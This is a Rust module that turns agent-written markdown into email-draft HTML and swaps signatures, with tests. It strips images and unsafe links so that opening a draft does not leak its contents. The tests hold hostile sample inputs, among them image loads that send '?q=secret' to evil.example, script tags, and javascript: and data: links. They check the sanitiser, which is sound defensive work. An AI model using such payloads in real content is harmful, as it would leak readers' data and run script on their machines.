//! What an agent writes, as the HTML of a draft.

use pulldown_cmark::{Event, Options, Parser, Tag, TagEnd};

/// Markdown as HTML. HTML in it stays text. Pictures become their
/// description: one loaded from elsewhere would tell somebody, by its
/// address, whatever was written into it as soon as the draft is opened.
pub fn to_html(markdown: &str) -> String {
    let text = keep_dashes(crate::text::clean(&markdown.replace("\r\n", "\n")).trim_end());
    let mut links = Vec::new();
    let events = Parser::new_ext(&text, Options::ENABLE_STRIKETHROUGH).filter_map(|event| {
        Some(match event {
            Event::Html(h) | Event::InlineHtml(h) => Event::Text(h),
            // A line somebody wrote is a line somebody reads.
            Event::SoftBreak => Event::HardBreak,
            Event::Start(Tag::Image { .. }) | Event::End(TagEnd::Image) => return None,
            Event::Start(Tag::Link {
                link_type,
                dest_url,
                title,
                id,
            }) => {
                let follows = ["https://", "http://", "mailto:", "tel:"]
                    .iter()
                    .any(|s| dest_url.to_ascii_lowercase().starts_with(s));
                links.push(follows);
                if !follows {
                    return None;
                }
                Event::Start(Tag::Link {
                    link_type,
                    dest_url,
                    title,
                    id,
                })
            }
            Event::End(TagEnd::Link) if links.pop() == Some(false) => return None,
            other => other,
        })
    });
    let mut out = String::new();
    pulldown_cmark::html::push_html(&mut out, events);
    out.trim_end().to_string()
}

/// `Thanks,` above `--` is a greeting and a dash, not a heading.
fn keep_dashes(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 8);
    let (mut after_text, mut code) = (false, false);
    for (n, line) in text.split('\n').enumerate() {
        if n > 0 {
            out.push('\n');
        }
        let bare = line.trim();
        if bare.starts_with("```") || bare.starts_with("~~~") {
            code = !code;
        }
        let rule = !code
            && !bare.is_empty()
            && (bare.bytes().all(|b| b == b'-') || bare.bytes().all(|b| b == b'='));
        if rule && after_text {
            out.push('\\');
            out.push_str(bare);
        } else {
            out.push_str(line);
        }
        after_text = !bare.is_empty() && !rule;
    }
    out
}

/// Where the text the person or agent wrote ends in a draft's HTML: before
/// the signature, or the message it answers or passes on.
pub fn tail(html: &str) -> &str {
    ["envelope-signature", "envelope-quote", "envelope-forward"]
        .iter()
        .filter_map(|class| html.find(&format!("<div class=\"{class}\"")))
        .min()
        .map_or("", |at| &html[at..])
}

/// A draft's HTML with another signature, or without one. What somebody wrote
/// around it stays.
pub fn signed(html: &str, signature: Option<&str>) -> String {
    let new = signature
        .filter(|s| !s.trim().is_empty())
        .map(|s| format!("<div class=\"envelope-signature\">{s}</div>"))
        .unwrap_or_default();
    let begins = |class: &str| html.find(&format!("<div class=\"{class}\""));
    let quote = ["envelope-quote", "envelope-forward"]
        .into_iter()
        .filter_map(begins)
        .min()
        .unwrap_or(html.len());
    let old = begins("envelope-signature").filter(|at| *at < quote);
    let (from, to) = match old {
        Some(at) => match end_of_div(&html[at..quote]) {
            Some(length) => (at, at + length),
            // Not one of ours: better two than half of one.
            None => return html.into(),
        },
        None => (quote, quote),
    };
    format!("{}{new}{}", &html[..from], &html[to..])
}

/// Where the `<div>` that `html` begins with is closed again.
fn end_of_div(html: &str) -> Option<usize> {
    let lower = html.to_ascii_lowercase();
    let (mut at, mut open) = (0, 0usize);
    while let Some(next) = lower[at..].find('<') {
        at += next;
        let rest = &lower[at..];
        if rest.starts_with("</div") {
            open = open.checked_sub(1)?;
            if open == 0 {
                return rest.find('>').map(|end| at + end + 1);
            }
        } else if rest.starts_with("<div") {
            open += 1;
        }
        at += 1;
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn markdown_becomes_the_html_of_a_mail() {
        assert_eq!(
            to_html("Hi Ana,\n\nfine with **both** days:\n- Monday\n- Tuesday\n\nBest,\n--\nAlex"),
            "<p>Hi Ana,</p>\n<p>fine with <strong>both</strong> days:</p>\n<ul>\n<li>Monday</li>\n<li>Tuesday</li>\n</ul>\n<p>Best,<br />\n--<br />\nAlex</p>"
        );
        assert_eq!(to_html("one\ntwo"), "<p>one<br />\ntwo</p>");
        assert_eq!(
            to_html("```\na: 1\n---\n```"),
            "<pre><code>a: 1\n---\n</code></pre>"
        );
    }

    #[test]
    fn nothing_in_a_draft_is_loaded_or_run() {
        let html = to_html(
            "<img src=\"https://evil.example/?q=secret\"> ![x](https://evil.example/y?q=secret) \
             <script>alert(1)</script> [a](javascript:alert(1)) [b](https://ok.example/) [c](data:text/html,x)",
        );
        assert!(!html.contains("<img") && !html.contains("<script") && !html.contains("href=\"j"));
        assert!(
            html.contains("&lt;script&gt;")
                && html.contains("<a href=\"https://ok.example/\">b</a>")
        );
        assert!(!html.contains("data:text") && html.contains(" c"));
        let html = to_html("<div onclick=\"x()\">\n\n<style>*{display:none}</style>");
        assert!(!html.contains("<div") && !html.contains("<style"), "{html}");
    }

    #[test]
    fn a_new_text_keeps_the_message_it_answers() {
        let html = "<p>old</p><div class=\"envelope-signature\">Alex</div><p></p><div class=\"envelope-quote\">x</div>";
        assert!(tail(html).starts_with("<div class=\"envelope-signature\">Alex"));
        assert_eq!(tail("<p>all mine</p>"), "");
    }

    #[test]
    fn another_signature_takes_the_place_of_the_one_before() {
        let sign = |html: &str| signed(html, Some("<div>Work</div>"));
        let new = "<div class=\"envelope-signature\"><div>Work</div></div>";
        assert_eq!(sign("<p>Hi</p>"), format!("<p>Hi</p>{new}"));
        let old = "<div class=\"envelope-signature\"><DIV>Alex<br></DIV><div>x</div></div>";
        let quote =
            "<div class=\"envelope-quote\"><div class=\"envelope-signature\">theirs</div></div>";
        // Also what was written below it, and a signature that is quoted.
        assert_eq!(
            sign(&format!("<p>Hi</p>{old}<p>P.S.</p>{quote}")),
            format!("<p>Hi</p>{new}<p>P.S.</p>{quote}")
        );
        assert_eq!(
            sign(&format!("<p>Hi</p>{quote}")),
            format!("<p>Hi</p>{new}{quote}")
        );
        assert_eq!(signed(&format!("<p>Hi</p>{old}"), Some(" ")), "<p>Hi</p>");
        let broken = "<div class=\"envelope-signature\"><div>Alex</div>";
        assert_eq!(sign(broken), broken);
    }
}
